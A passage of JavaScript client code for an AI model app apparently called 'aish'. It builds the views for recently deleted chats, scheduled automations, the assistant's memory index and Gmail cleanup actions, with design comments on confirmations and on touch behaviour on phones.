// 4. ONLY THE SECOND ONE IS IRREVERSIBLE, and it is the only one behind
//    [CONFIRM]. Putting a modal in front of the restore too would make the two
//    read as equally serious, which is precisely the reading that made the
//    original delete's modal worth writing.
let trashRows = [];        // what the server last said is in the trash
// How long the trash holds a chat, stated by the server on every hello. It is
// the server's policy, so this file keeps no copy of the number — a duplicated
// 30 here would go on saying 30 the day the server stopped meaning it.
let trashKeepDays = 0;
let trashExpanded = false; // collapsed until asked for: these are chats you deleted

// How long ago a chat was deleted. Deliberately NOT `sessionStamp`, which
// answers "when did this chat last do something" in clock time — on this row
// that reads as activity, and the only question here is how much of the window
// is left.
function trashStamp(deletedAt, now = Date.now()) {
  const days = Math.floor((now - deletedAt * 1000) / DAY_MS);
  if (days <= 0) return "Deleted today";
  if (days === 1) return "Deleted yesterday";
  return `Deleted ${days} days ago`;
}

function trashRow(entry) {
  const row = document.createElement("button");
  row.className = "row trash-row";
  row.dataset.entry = entry.entry;
  const body = document.createElement("span");
  body.className = "session-body";
  const title = document.createElement("span");
  title.className = "title";
  title.textContent = entry.title;
  const when = document.createElement("span");
  when.className = "snippet";
  when.textContent = trashStamp(entry.deleted_at);
  body.append(title, when);
  row.append(body);
  row.onclick = () => openTrashSheet(entry);
  return row;
}

// Appended by renderSessions after every other band. Renders NOTHING when the
// trash is empty — a permanent "Recently deleted (0)" row is a control that
// never does anything, sitting under the list you actually navigate by.
function renderTrashSection(list, rows) {
  if (!rows.length) return;
  const head = document.createElement("button");
  head.className = "section-label trash-head";
  head.id = "trash-head";
  head.setAttribute("aria-expanded", String(trashExpanded));
  head.textContent = `${trashExpanded ? "▾" : "▸"} Recently deleted (${rows.length})`;
  head.onclick = () => {
    trashExpanded = !trashExpanded;
    renderSessionsFromCache();
  };
  list.appendChild(head);
  if (!trashExpanded) return;
  for (const entry of rows) list.appendChild(trashRow(entry));
  if (trashKeepDays) {
    const note = document.createElement("div");
    note.className = "trash-note";
    note.textContent = `Chats here are deleted for good after ${trashKeepDays} days.`;
    list.appendChild(note);
  }
}

function openTrashSheet(entry) {
  // The slide-over rail sits ABOVE every sheet (z-index 30 over 20) and does
  // not stack with one — `openSessionRail` hides them all. A sheet raised from
  // inside it therefore opens BEHIND it, and on a phone the tap looks like it
  // did nothing: a headless-Chrome run at 414px found "Restore chat" visible
  // but unreachable, the rail intercepting every click. So the row does what
  // picking a chat does (`railRow`): stands the rail down first. Docked, this
  // is a no-op and the sheet is inset beside the rail by CSS.
  closeSessionRail();
  openSheet("trash-sheet");
  $("trash-sheet-title").textContent = entry.title;
  $("trash-sheet-when").textContent = trashStamp(entry.deleted_at);
  // Captured when the sheet is OPENED, never read back when a button is
  // pressed: the list under it is repainted by every `trash_list` the server
  // sends, and an action must land on the chat that was asked about.
  $("trash-restore").onclick = () => {
    closeSheets();
    act({ type: "restore_session", entry: entry.entry }, { label: "restoring that chat" });
  };
  $("trash-purge").onclick = () => {
    closeSheets();
    askPurgeChat(entry);
  };
}

// The one irreversible step in #177, so it keeps the wording the plain delete
// gave up: there is genuinely nothing after this.
function askPurgeChat(entry) {
  askConfirm({
    title: "Delete this chat permanently?",
    body:
      `Deletes "${entry.title}" and its log file on the server for good. ` +
      "It will not be in Recently deleted afterwards, and nothing can bring " +
      "it back. This cannot be undone.",
    verb: "Delete",
    action: () =>
      act({ type: "purge_session", entry: entry.entry }, { label: "deleting that chat" }),
  });
}

function onTrashList(event) {
  trashRows = event.entries || [];
  // Nothing left to expand: a section that vanishes while open would otherwise
  // come back expanded at the next delete, which nobody asked for.
  if (!trashRows.length) trashExpanded = false;
  if (railIsOpen()) renderSessionsFromCache();
}

// The mirror dropped this device's copy when the chat was deleted
// ([MIRROR-FORGET]) — deliberately, and the server is holding the bytes, so
// the repair is to sync rather than to have kept a ghost. Ask for the list so
// the row is back where it belongs, and let the mirror refetch on its own
// schedule.
function onSessionRestored(event) {
  rosterBaseline(event.seq);
  showToast("chat restored");
  requestSessions($("sessions-search").value || "");
  offlineSyncSoon();
}

// [AUTOMATIONS-START]
// The owner's automations (#5): what the terminal's `/tasks` shows and does,
// as a sheet a phone can reach without typing. The rows are the SERVER's —
// built by the same helpers that print the terminal's listing — and nothing
// here derives a fact about a task: the sheet paints what it is told, and the
// one mapping it owns is which buttons a stated state offers.
//
// Fetched when the sheet opens and answered afresh after every action; a
// change made elsewhere while it is open is not pushed, and shows on the next
// fetch. The writers are the terminal's own toggle and shredder: they rewrite
// `enabled` on a file that exists or delete one, and can never create one, so
// the approval card stays the only author of what an automation does.

function openAutomationsSheet() {
  // Raised from the rail's workspace entry on a phone too: stand the
  // slide-over down first, or the sheet opens behind it ([TRASH]'s lesson).
  closeSessionRail();
  openSheet("automations-sheet");
  setAutomationsStatus("Loading…", "");
  send({ type: "automations" });
}

function setAutomationsStatus(text, kind) {
  const status = $("automations-status");
  status.textContent = text;
  status.className = kind ? `auto-status ${kind}` : "auto-status";
  status.hidden = !text;
}

// What a row can be asked to do, from the state the server stated. ENDED
// offers only Delete: the server refuses a resume past the end and a run by
// hand past it, so a button for either would be a control that always fails.
function automationActions(row) {
  if (row.state === "enabled") return ["pause", "run", "delete"];
  if (row.state === "DISABLED") return ["resume", "delete"];
  return ["delete"];
}

function automationLine(className, text) {
  const line = document.createElement("div");
  line.className = className;
  line.textContent = text;
  return line;
}

function automationButton(label, className, onPress) {
  const button = document.createElement("button");
  button.type = "button";
  button.className = className;
  button.textContent = label;
  button.onclick = onPress;
  return button;
}

// Each handler closes over the id of the ROW it was built for, never a
// selection read back at press time: a fresh listing repaints the sheet under
// the finger, and a press must land on the automation that was on screen.
function automationRow(row) {
  const item = document.createElement("div");
  item.className = `auto-row state-${row.state.toLowerCase()}`;
  item.dataset.task = row.id;
  const head = document.createElement("div");
  head.className = "auto-head";
  head.append(
    automationLine("auto-id", row.note ? `${row.id} — ${row.note}` : row.id),
    automationLine("auto-state", row.state),
  );
  item.append(head);
  item.append(automationLine("auto-line", `${row.kind} · ${row.when} · notify ${row.notify}`));
  item.append(automationLine("auto-line", row.ran ? `${row.stands} · ${row.ran}` : row.stands));
  // The grants are on the row because resuming re-arms unattended runs that
  // carry them — the card's own words for each.
  if (row.allow && row.allow.length) {
    item.append(automationLine("auto-grant",
      `Runs without asking: commands starting with ${row.allow.join(", ")} (plus read-only ones)`));
  }
  if (row.sites && row.sites.length) {
    item.append(automationLine("auto-grant",
      `Presses things as you, without the per-site card, on: ${row.sites.join(", ")}`));
  }
  const actions = document.createElement("div");
  actions.className = "auto-actions";
  const id = row.id;
  for (const action of automationActions(row)) {
    if (action === "pause") {
      actions.append(automationButton("Pause", "auto-btn", () =>
        act({ type: "automation_enable", task: id, enabled: false }, { label: "pausing that automation" })));
    } else if (action === "resume") {
      actions.append(automationButton("Resume", "auto-btn", () =>
        act({ type: "automation_enable", task: id, enabled: true }, { label: "resuming that automation" })));
    } else if (action === "run") {
      actions.append(automationButton("Run now", "auto-btn", () => {
        act({ type: "run_now", task: id }, { label: "starting that run" });
        send({ type: "automations" });
      }));
    } else {
      actions.append(automationButton("Delete", "auto-btn danger", () => askDeleteAutomation(id)));
    }
  }
  item.append(actions);
  return item;
}

function problemRow(problem) {
  const item = document.createElement("div");
  item.className = "auto-row state-problem";
  item.dataset.task = problem.id;
  const head = document.createElement("div");
  head.className = "auto-head";
  head.append(automationLine("auto-id", problem.file), automationLine("auto-state", "PROBLEM"));
  item.append(head);
  item.append(automationLine("auto-line", "not a runnable automation, so it will not run:"));
  item.append(automationLine("auto-line auto-error", problem.error));
  const actions = document.createElement("div");
  actions.className = "auto-actions";
  const id = problem.id;
  actions.append(automationButton("Delete", "auto-btn danger", () => askDeleteAutomation(id)));
  item.append(actions);
  return item;
}

// Through the shared [CONFIRM] modal: there is no trash for an automation, and
// the only way back is a new one, which comes on its own approval card.
function askDeleteAutomation(id) {
  askConfirm({
    title: `Delete automation ${id}?`,
    body:
      `Deletes the automation file ${id}.json, so it stops running. There is no ` +
      "Recently deleted for automations and no way back short of asking aish for " +
      "a new one, which comes on its own approval card. A run already in progress " +
      "is not stopped.",
    verb: "Delete",
    action: () => act({ type: "automation_delete", task: id }, { label: "deleting that automation" }),
  });
}

function onAutomations(event) {
  const list = $("automations-list");
  list.textContent = "";
  const rows = event.rows || [];
  const problems = event.problems || [];
  for (const row of rows) list.appendChild(automationRow(row));
  for (const problem of problems) list.appendChild(problemRow(problem));
  for (const note of event.notes || []) list.appendChild(automationLine("auto-note", note));
  if (!rows.length && !problems.length && !event.error) {
    list.appendChild(automationLine("auto-note",
      "No automations — ask aish for one (“check the portal after 10pm”); each " +
      "comes on its own approval card."));
  }
  // Said in the status line pinned above the list, not a toast: the list is
  // the scroller, so the line stays in view wherever the press happened, and
  // these sentences are too long for a pill.
  if (event.error) {
    setAutomationsStatus(event.error, "error");
  } else if (event.outcome) {
    setAutomationsStatus(event.outcome, "");
  } else {
    setAutomationsStatus("", "");
  }
}

$("ws-automations").onclick = () => openAutomationsSheet();
// [AUTOMATIONS-END]
// [TRASH-END]

// [MEMORY-VIEW-START]
let memoryFilter = "all";
let memoryTimer = null;
let memoryCatalogSeq = 0;
let memoryDetailSeq = 0;

function memoryApiUrl(path, params) {
  const qs = new URLSearchParams(params);
  if (token) qs.set("token", token);
  return `${BASE}${path}?${qs.toString()}`;
}

function openMemorySheet(initialQuery) {
  memoryFilter = "all";
  $("memory-search").value = String(initialQuery || "");
  for (const pill of $("memory-filters").querySelectorAll(".mem-pill")) {
    pill.classList.toggle("active", pill.dataset.filter === memoryFilter);
  }
  $("memory-detail").hidden = true;
  $("memory-list").hidden = false;
  $("memory-summary").textContent = "Loading memory index…";
  $("memory-list").textContent = "";
  openSheet("memory-sheet");
  loadMemoryCatalog();
}

async function loadMemoryCatalog() {
  const seq = ++memoryCatalogSeq;
  const q = $("memory-search").value.trim();
  const list = $("memory-list");
  try {
    const res = await fetch(
      memoryApiUrl("memory", {
        q,
        filter: memoryFilter,
        session: currentSession || "",
      }),
      { cache: "no-store" },
    );
    if (!res.ok) throw new Error(`HTTP ${res.status}`);
    const data = await res.json();
    if (seq !== memoryCatalogSeq) return;
    renderMemorySheet(data);
  } catch (err) {
    if (seq !== memoryCatalogSeq) return;
    $("memory-summary").textContent = `Could not load memory index (${err.message || err})`;
    list.textContent = "";
  }
}

function renderMemorySheet(data) {
  const sum = (data && data.summary) || {};
  $("memory-summary").textContent =
    `${sum.total_active || 0} active · ${sum.pinned || 0} pinned · ` +
    `${sum.memory || 0} memories · ${sum.entities || 0} entities · ` +
    `${sum.skills || 0} skills · ${sum.stale || 0} stale/expiring`;
  const list = $("memory-list");
  list.textContent = "";
  const entries = (data && data.entries) || [];
  if (!entries.length) {
    const empty = document.createElement("div");
    empty.className = "mem-row";
    empty.textContent = "No matching memory or context entries.";
    list.appendChild(empty);
    return;
  }
  for (const item of entries) {
    const row = document.createElement("button");
    row.type = "button";
    row.className = "mem-row";
    const top = document.createElement("div");
    top.className = "mem-row-top";
    const nameEl = document.createElement("span");
    nameEl.className = "mem-name";
    nameEl.textContent = item.name || item.slug || "";
    top.appendChild(nameEl);

    const badges = [];
    if (item.pinned) badges.push(["PINNED", "pinned"]);
    else badges.push([item.slot === "third_party" ? "3P" : (item.kind || "mem").toUpperCase(), ""]);
    if (item.stale) badges.push(["STALE", "stale"]);
    if (item.expiring_soon) badges.push(["EXPIRING", "stale"]);
    if (!item.active) badges.push([item.superseded_by ? "SUPERSEDED" : "RETIRED", "stale"]);
    for (const [label, cls] of badges) {
      const b = document.createElement("span");
      b.className = "mem-badge" + (cls ? " " + cls : "");
      b.textContent = label;
      top.appendChild(b);
    }
    row.appendChild(top);

    if (item.description) {
      const desc = document.createElement("div");
      desc.className = "mem-desc";
      desc.textContent = item.description;
      row.appendChild(desc);
    }
    const metaParts = [`fresh ${Math.round((item.freshness || 0) * 100)}%`];
    if (item.verified_at) metaParts.push(`verified ${item.verified_at}`);
    else if (item.updated_at) metaParts.push(`updated ${item.updated_at}`);
    if (item.expires) metaParts.push(`expires ${item.expires}`);
    if (item.superseded_by) metaParts.push(`→ ${item.superseded_by}`);
    const meta = document.createElement("div");
    meta.className = "mem-meta";
    meta.textContent = metaParts.join(" · ");
    row.appendChild(meta);
    row.onclick = () => openMemoryEntry(item.key);
    list.appendChild(row);
  }
}

async function openMemoryEntry(key) {
  const seq = ++memoryDetailSeq;
  $("memory-list").hidden = true;
  $("memory-detail").hidden = false;
  $("memory-detail-path").textContent = key;
  $("memory-detail-md").textContent = "Loading…";
  try {
    const res = await fetch(memoryApiUrl("memory/entry", { key }), { cache: "no-store" });
    if (!res.ok) throw new Error(`HTTP ${res.status}`);
    const data = await res.json();
    if (seq !== memoryDetailSeq) return;
    const entry = data && data.entry;
    $("memory-detail-path").textContent = (entry && entry.path) || key;
    $("memory-detail-md").textContent = (entry && entry.markdown) || "";
  } catch (err) {
    if (seq !== memoryDetailSeq) return;
    $("memory-detail-md").textContent = `Could not load Markdown source (${err.message || err})`;
  }
}

if ($("rail-memory-btn")) $("rail-memory-btn").onclick = () => openMemorySheet("");
if ($("ws-memory")) $("ws-memory").onclick = () => openMemorySheet("");
if ($("memory-detail-back")) {
  $("memory-detail-back").onclick = () => {
    $("memory-detail").hidden = true;
    $("memory-list").hidden = false;
  };
}
if ($("memory-detail-copy")) {
  $("memory-detail-copy").onclick = async () => {
    const md = $("memory-detail-md") ? $("memory-detail-md").textContent : "";
    if (!md) return;
    try {
      await navigator.clipboard.writeText(md);
      showToast("Copied Markdown");
    } catch (_) {
      showToast("Could not copy Markdown");
    }
  };
}
if ($("memory-filters")) {
  $("memory-filters").onclick = (e) => {
    const pill = e.target.closest(".mem-pill");
    if (!pill || !pill.dataset.filter) return;
    memoryFilter = pill.dataset.filter;
    for (const p of $("memory-filters").querySelectorAll(".mem-pill")) {
      p.classList.toggle("active", p.dataset.filter === memoryFilter);
    }
    $("memory-detail").hidden = true;
    $("memory-list").hidden = false;
    loadMemoryCatalog();
  };
}
if ($("memory-search")) {
  $("memory-search").oninput = () => {
    clearTimeout(memoryTimer);
    memoryTimer = setTimeout(() => {
      $("memory-detail").hidden = true;
      $("memory-list").hidden = false;
      loadMemoryCatalog();
    }, 150);
  };
}
// [MEMORY-VIEW-END]

// [MAIL-VIEW-START]
let mailMode = "inbox";
let mailLimit = "";
let mailTimer = null;
let mailSeq = 0;
let mailNotice = null;
let mailHidePreview = null;
let mailBusy = false;

function syncMailPills(mode) {
  if (!$("mail-filters")) return;
  for (const pill of $("mail-filters").querySelectorAll(".mem-pill")) {
    pill.classList.toggle("active", pill.dataset.mode === mode);
  }
}

function openMailSheet(mode, initialQuery, limit) {
  mailMode = mode === "actions" || mode === "search" ? mode : "inbox";
  mailLimit = limit ? String(limit) : "";
  mailNotice = null;
  mailHidePreview = null;
  $("mail-search").value = String(initialQuery || "");
  syncMailPills(mailMode);
  $("mail-summary").textContent = "Loading inbox view…";
  $("mail-list").textContent = "";
  openSheet("mail-sheet");
  loadMailSheet();
}

async function loadMailSheet() {
  const seq = ++mailSeq;
  const searchEl = $("mail-search");
  const q = ((searchEl && searchEl.value) || "").trim();
  const mode = (q && mailMode !== "actions") ? "search" : mailMode;
  syncMailPills(mode);
  const list = $("mail-list");
  try {
    const params = { mode, q };
    if (mailLimit) params.limit = mailLimit;
    const res = await fetch(memoryApiUrl("mail", params), { cache: "no-store" });
    if (!res.ok) throw new Error(`HTTP ${res.status}`);
    const data = await res.json();
    if (seq !== mailSeq) return;
    renderMailSheet(data);
  } catch (err) {
    if (seq !== mailSeq) return;
    $("mail-summary").textContent = `Could not load /mail (${err.message || err})`;
    list.textContent = "";
  }
}

async function postMailAction(endpoint, payload, okFallback) {
  if (mailBusy) return null;
  mailBusy = true;
  try {
    const res = await fetch(memoryApiUrl(endpoint, {}), {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(payload || {}),
      cache: "no-store",
    });
    const data = await res.json().catch(() => ({}));
    if (!res.ok || data.ok === false) {
      throw new Error(data.error || data.text || `HTTP ${res.status}`);
    }
    if (data.confirm_required) {
      return data;
    }
    mailHidePreview = null;
    mailNotice = {
      kind: "ok",
      text: data.summary || data.text || okFallback || "Saved.",
    };
    await loadMailSheet();
    return data;
  } catch (err) {
    mailNotice = { kind: "err", text: String((err && err.message) || err || "Action failed") };
    await loadMailSheet();
    return null;
  } finally {
    mailBusy = false;
  }
}

function makeMailButton(label, cls, onClick) {
  const btn = document.createElement("button");
  btn.type = "button";
  btn.className = "mail-act-btn" + (cls ? " " + cls : "");
  btn.textContent = label;
  btn.onclick = onClick;
  return btn;
}

function appendMailNotice(list) {
  if (!mailNotice || !mailNotice.text) return;
  const el = document.createElement("div");
  el.className = `mail-feedback ${mailNotice.kind === "err" ? "err" : "ok"}`;
  el.textContent = mailNotice.text;
  list.appendChild(el);
}

function renderMailActionsItems(list, items, live) {
  const pending = items.pending || [];
  const recent = items.recent || [];

  const intro = document.createElement("div");
  intro.className = "mail-row mail-section-head";
  const headRow = document.createElement("div");
  headRow.className = "mail-head-row";
  const title = document.createElement("div");
  title.className = "mail-head";
  title.textContent = `Pending Gmail cleanups (${pending.length})`;
  headRow.appendChild(title);
  if (pending.length) {
    const acts = document.createElement("div");
    acts.className = "mail-actions";
    acts.appendChild(
      makeMailButton("Run Pending Gmail Cleanups", "primary", () =>
        postMailAction("mail/actions/apply", {}, "Applied pending Gmail cleanups."),
      ),
    );
    headRow.appendChild(acts);
  }
  intro.appendChild(headRow);
  const sub = document.createElement("div");
  sub.className = "mail-line";
  sub.textContent = live
    ? "Automatic cleanup is enabled, or click Run to apply specific cleanups immediately."
    : "Automatic schedule is off — click Run on an item (or Run Pending Gmail Cleanups) to apply in Gmail.";
  intro.appendChild(sub);
  list.appendChild(intro);

  if (!pending.length) {
    const empty = document.createElement("div");
    empty.className = "mail-row";
    empty.textContent = "No pending Gmail cleanups right now.";
    list.appendChild(empty);
  } else {
    for (const act of pending) {
      const row = document.createElement("div");
      row.className = "mail-row";
      const top = document.createElement("div");
      top.className = "mail-head-row";
      const head = document.createElement("div");
      head.className = "mail-head";
      head.textContent = `${act.sender || "?"} — ${act.subject || "(no subject)"}`;
      const badges = document.createElement("div");
      badges.className = "mail-badges";
      badges.appendChild(makeMailChip(
        act.action_label || act.action || "Action",
        act.action === "trash" ? "mail-badge bad" : "mail-badge info",
      ));
      top.appendChild(head);
      top.appendChild(badges);
      row.appendChild(top);
      if (act.reason) {
        const line = document.createElement("div");
        line.className = "mail-line";
        line.textContent = act.reason;
        row.appendChild(line);
      }
      const actions = document.createElement("div");
      actions.className = "mail-actions";
      actions.appendChild(
        makeMailButton("Run", "primary", () =>
          postMailAction(
            "mail/actions/apply",
            { digests: [act.digest] },
            `Applied ${act.action_label || "cleanup"}.`,
          ),
        ),
      );
      row.appendChild(actions);
      list.appendChild(row);
    }
  }

  const histHead = document.createElement("div");
  histHead.className = "mail-row mail-section-head";
  const hTitle = document.createElement("div");
  hTitle.className = "mail-head";
  hTitle.textContent = `Recent activity (${recent.length})`;
  histHead.appendChild(hTitle);
  list.appendChild(histHead);

  if (!recent.length) {
    const emptyHist = document.createElement("div");
    emptyHist.className = "mail-row";
    emptyHist.textContent = "No recent Gmail cleanups recorded yet.";
    list.appendChild(emptyHist);
    return;
  }
  for (const entry of recent) {
    const row = document.createElement("div");
    row.className = "mail-row";
    const top = document.createElement("div");
    top.className = "mail-head-row";
    const head = document.createElement("div");
    head.className = "mail-head";
    head.textContent = `${entry.when || ""}  ${entry.sender || "?"} — ${entry.subject || "(no subject)"}`;
    const badges = document.createElement("div");
    badges.className = "mail-badges";
    const cls = entry.status === "executed" ? "ok" : (entry.status === "error" ? "bad" : "warn");
    badges.appendChild(makeMailChip(entry.status_label || entry.status || "Recorded", `mail-badge ${cls}`));
    top.appendChild(head);
    top.appendChild(badges);
    row.appendChild(top);
    const detail = document.createElement("div");
    detail.className = "mail-line";
    detail.textContent = `${entry.action_label || entry.action}${entry.reason ? ` — ${entry.reason}` : ""}`;
    row.appendChild(detail);
    list.appendChild(row);
  }
}

function renderMailInboxItems(list, data, rawLines, items) {
  const healthLines = (rawLines || []).filter((l) => /^watcher:/i.test(String((l && l.text) || "").trim()));
  if (healthLines.length) {
    const healthRow = document.createElement("div");
    healthRow.className = "mail-row";
    for (const h of healthLines) {
      const el = document.createElement("div");
      el.className = `mail-line ${h.style || "body"}`;
      el.textContent = h.text || "";
      healthRow.appendChild(el);
    }
    list.appendChild(healthRow);
  }
  for (const item of items) {
    const row = document.createElement("div");
    row.className = "mail-row";
    const top = document.createElement("div");
    top.className = "mail-head-row";
    const head = document.createElement("div");
    head.className = "mail-head";
    const box = item.mailbox ? `  [${item.mailbox}]` : "";
    head.textContent = `${item.when || ""}  ${item.sender || "?"} — ${item.subject || "(no subject)"}${box}`;
    const badges = document.createElement("div");
    badges.className = "mail-badges";
    if (item.disposition) {
      const cls = item.disposition === "surface"
        ? "ok"
        : (item.disposition === "hold" ? "warn" : (item.disposition === "expire_after_grace" ? "bad" : ""));
      badges.appendChild(makeMailChip(
        (item.disposition_label || item.disposition).toUpperCase(),
        "mail-badge" + (cls ? " " + cls : ""),
      ));
    }
    if (item.open_item) badges.appendChild(makeMailChip("OPEN ITEM", "mail-badge info"));
    if (item.cautioned) badges.appendChild(makeMailChip("CAUTION", "mail-badge warn"));
    if (item.correction === "needed_action") badges.appendChild(makeMailChip("NOT JUNK", "mail-badge ok"));
    if (item.correction === "junk") badges.appendChild(makeMailChip("MARKED JUNK", "mail-badge bad"));
    top.appendChild(head);
    top.appendChild(badges);
    row.appendChild(top);

    if (item.kind || item.meaning) {
      const summaryLine = document.createElement("div");
      summaryLine.className = "mail-line";
      summaryLine.textContent = `Summary: ${item.kind || ""}${item.meaning ? ` — ${item.meaning}` : ""}`;
      row.appendChild(summaryLine);
    } else if (item.ending) {
      const endingLine = document.createElement("div");
      endingLine.className = "mail-line";
      endingLine.textContent = `Status: ${item.ending}${item.why ? ` — ${item.why}` : ""}`;
      row.appendChild(endingLine);
    }
    if (item.wanted || item.disposition_label) {
      const planLine = document.createElement("div");
      planLine.className = "mail-line";
      let planTxt = `Plan: ${item.disposition_label || "pending"}`;
      if (item.wanted) planTxt += `; needs of you: ${item.wanted}`;
      if (item.deadline) planTxt += ` by ${item.deadline}`;
      planLine.textContent = planTxt;
      row.appendChild(planLine);
    }
    if (Array.isArray(item.checks) && item.checks.length) {
      const checksLine = document.createElement("div");
      checksLine.className = "mail-line gate";
      checksLine.textContent = `Checks: ${item.checks.join(" · ")}`;
      row.appendChild(checksLine);
    }

    const actions = document.createElement("div");
    actions.className = "mail-actions";
    if (item.can_done) {
      actions.appendChild(makeMailButton("Mark Done", "primary", () =>
        postMailAction("mail/items/act", { action: "resolve", ref: item.item_ref || item.digest }, "Marked done."),
      ));
    }
    if (item.can_mark_needed) {
      actions.appendChild(makeMailButton("Not Junk", "", () =>
        postMailAction(
          "mail/prefs/act",
          { kind: "correction", digest: item.digest, label: "needed_action" },
          "Saved correction: needs your action.",
        ),
      ));
    }
    if (item.can_mark_junk) {
      actions.appendChild(makeMailButton("Junk", "danger", () =>
        postMailAction(
          "mail/prefs/act",
          { kind: "correction", digest: item.digest, label: "junk" },
          "Marked as junk.",
        ),
      ));
    }
    if (item.can_hide_sender) {
      actions.appendChild(makeMailButton("Hide Sender", "", async () => {
        const preview = await postMailAction(
          "mail/prefs/act",
          { kind: "hide", sender: item.raw_sender, confirm: false },
          "",
        );
        if (preview && preview.confirm_required) {
          mailHidePreview = {
            digest: item.digest,
            sender: item.raw_sender,
            preview: preview.preview || preview.sentence || `Hide ${item.raw_sender}`,
          };
          renderMailSheet({ ...data, lines: rawLines, items });
        }
      }));
    }
    if (actions.childElementCount) row.appendChild(actions);

    if (mailHidePreview && mailHidePreview.digest === item.digest && mailHidePreview.sender === item.raw_sender) {
      const box = document.createElement("div");
      box.className = "mail-confirm";
      const previewTxt = document.createElement("div");
      previewTxt.className = "mail-line";
      previewTxt.textContent = mailHidePreview.preview;
      const confirmActs = document.createElement("div");
      confirmActs.className = "mail-actions";
      confirmActs.appendChild(makeMailButton("Confirm Hide", "primary", () =>
        postMailAction(
          "mail/prefs/act",
          { kind: "hide", sender: item.raw_sender, confirm: true },
          `Now hiding future emails from ${item.raw_sender}.`,
        ),
      ));
      confirmActs.appendChild(makeMailButton("Cancel", "", () => {
        mailHidePreview = null;
        renderMailSheet({ ...data, lines: rawLines, items });
      }));
      box.appendChild(previewTxt);
      box.appendChild(confirmActs);
      row.appendChild(box);
    }
    list.appendChild(row);
  }
}

function mailLineBadges(text) {
  const badges = [];
  const bracket = /^\s*\[([a-z0-9_-]+)\]/i.exec(text);
  if (bracket) {
    const tag = bracket[1].toLowerCase();
    const cls = tag === "shadow" ? "warn" : (tag === "executed" || tag === "applied" ? "ok" : "info");
    badges.push([tag.toUpperCase(), cls]);
  }
  const would = /\bwould:\s*([a-z_]+)/i.exec(text);
  if (would) {
    const disp = would[1].toLowerCase();
    const label = disp === "expire_after_grace" ? "EXPENDABLE" : disp.replace(/_/g, " ").toUpperCase();
    const cls = disp === "surface" ? "ok" : (disp === "hold" ? "warn" : (disp === "expire_after_grace" ? "bad" : ""));
    badges.push([label, cls]);
  }
  if (/\[CLAMPED/i.test(text) || /\[KEEPER-CLAMPED/i.test(text)) {
    badges.push(["CLAMPED", "warn"]);
  }
  return badges;
}

function humanizeMailLine(text) {
  let out = String(text || "").trim();
  const actMatch = /^\[([a-z0-9_-]+)\]\s+([a-z_]+)(?:\s+(\S+))?(?:\s+—\s*(.*))?$/i.exec(out);
  if (actMatch) {
    const status = actMatch[1].toLowerCase();
    const verb = actMatch[2].toLowerCase().replace(/_/g, " ");
    const target = actMatch[3] || "";
    const reason = actMatch[4] || "";
    const prefix = status === "shadow" ? "Dry-run: would" : (status === "executed" || status === "applied" ? "Applied:" : `${status}:`);
    out = `${prefix} ${verb}${target ? ` "${target}"` : ""}${reason ? ` — ${reason}` : ""}`;
  }
  return out
    .replace(/^reading:\s*/i, "Summary: ")
    .replace(/^would:\s*/i, "Plan: ")
    .replace(/^gate:\s*/i, "Checks: ")
    .replace(/\bexpire_after_grace\b/g, "expendable")
    .replace(/\bcannot_tell\b/g, "unclear")
    .replace(/\bsurface\b/g, "keep visible");
}

function makeMailChip(label, cls) {
  const el = document.createElement("span");
  el.className = cls;
  el.textContent = label;
  return el;
}

function renderMailSheet(data) {
  const live = Boolean(data && data.actuation_enabled);
  const autoclose = Boolean(data && data.stale_autoclose);
  const summary = $("mail-summary");
  if (summary.replaceChildren) summary.replaceChildren();
  else summary.textContent = "";
  summary.appendChild(makeMailChip(
    live ? "LIVE actuation enabled" : "Shadow mode (dry-run)",
    live ? "status-chip live" : "status-chip shadow",
  ));
  summary.appendChild(makeMailChip(
    autoclose ? "Auto-close stale: on" : "Auto-close stale: off",
    "status-chip",
  ));
  const list = $("mail-list");
  if (list.replaceChildren) list.replaceChildren();
  else list.textContent = "";
  appendMailNotice(list);
  const rawLines = (data && data.lines) || [];
  const mode = (data && data.mode) || mailMode;
  if (mode === "actions" && data && data.items && !Array.isArray(data.items) && Array.isArray(data.items.pending)) {
    renderMailActionsItems(list, data.items, live);
    return;
  }
  if (mode === "inbox" && data && Array.isArray(data.items) && data.items.length) {
    renderMailInboxItems(list, data, rawLines, data.items);
    return;
  }
  const lines = rawLines.filter((item) => !/^inbox actuation:/i.test(String((item && item.text) || "").trim()));
  if (!lines.length) {
    const empty = document.createElement("div");
    empty.className = "mail-row";
    empty.textContent = "No inbox records yet.";
    list.appendChild(empty);
    return;
  }
  let currentGroup = null;
  let currentBadges = null;
  for (const item of lines) {
    const style = (item && item.style) || "body";
    const text = (item && item.text) || "";
    if (style === "head" || !currentGroup) {
      currentGroup = document.createElement("div");
      currentGroup.className = "mail-row";
      if (style === "head") {
        const headRow = document.createElement("div");
        headRow.className = "mail-head-row";
        const headEl = document.createElement("div");
        headEl.className = "mail-head";
        headEl.textContent = text;
        currentBadges = document.createElement("div");
        currentBadges.className = "mail-badges";
        headRow.appendChild(headEl);
        headRow.appendChild(currentBadges);
        currentGroup.appendChild(headRow);
      } else {
        currentBadges = null;
        const lineEl = document.createElement("div");
        lineEl.className = `mail-line ${style}`;
        lineEl.textContent = humanizeMailLine(text);
        currentGroup.appendChild(lineEl);
      }
      list.appendChild(currentGroup);
      continue;
    }
    if (currentBadges) {
      for (const [label, cls] of mailLineBadges(text)) {
        currentBadges.appendChild(makeMailChip(label, "mail-badge" + (cls ? " " + cls : "")));
      }
    }
    const lineEl = document.createElement("div");
    lineEl.className = `mail-line ${style}`;
    lineEl.textContent = humanizeMailLine(text);
    currentGroup.appendChild(lineEl);
  }
}

if ($("rail-mail-btn")) $("rail-mail-btn").onclick = () => openMailSheet("inbox", "");
if ($("ws-mail")) $("ws-mail").onclick = () => openMailSheet("inbox", "");
if ($("ws-mail-actions")) $("ws-mail-actions").onclick = () => openMailSheet("actions", "");
if ($("mail-filters")) {
  $("mail-filters").onclick = (e) => {
    const pill = e.target.closest(".mem-pill");
    if (!pill || !pill.dataset.mode) return;
    mailMode = pill.dataset.mode;
    mailNotice = null;
    mailHidePreview = null;
    if (mailMode !== "search") $("mail-search").value = "";
    syncMailPills(mailMode);
    loadMailSheet();
  };
}
if ($("mail-search")) {
  $("mail-search").oninput = () => {
    clearTimeout(mailTimer);
    mailTimer = setTimeout(() => {
      if ($("mail-search").value.trim() && mailMode === "inbox") mailMode = "search";
      loadMailSheet();
    }, 150);
  };
}
// [MAIL-VIEW-END]

// [VERSION-VIEW-START]
function safeGithubUrl(raw) {
  if (typeof raw !== "string") return "";
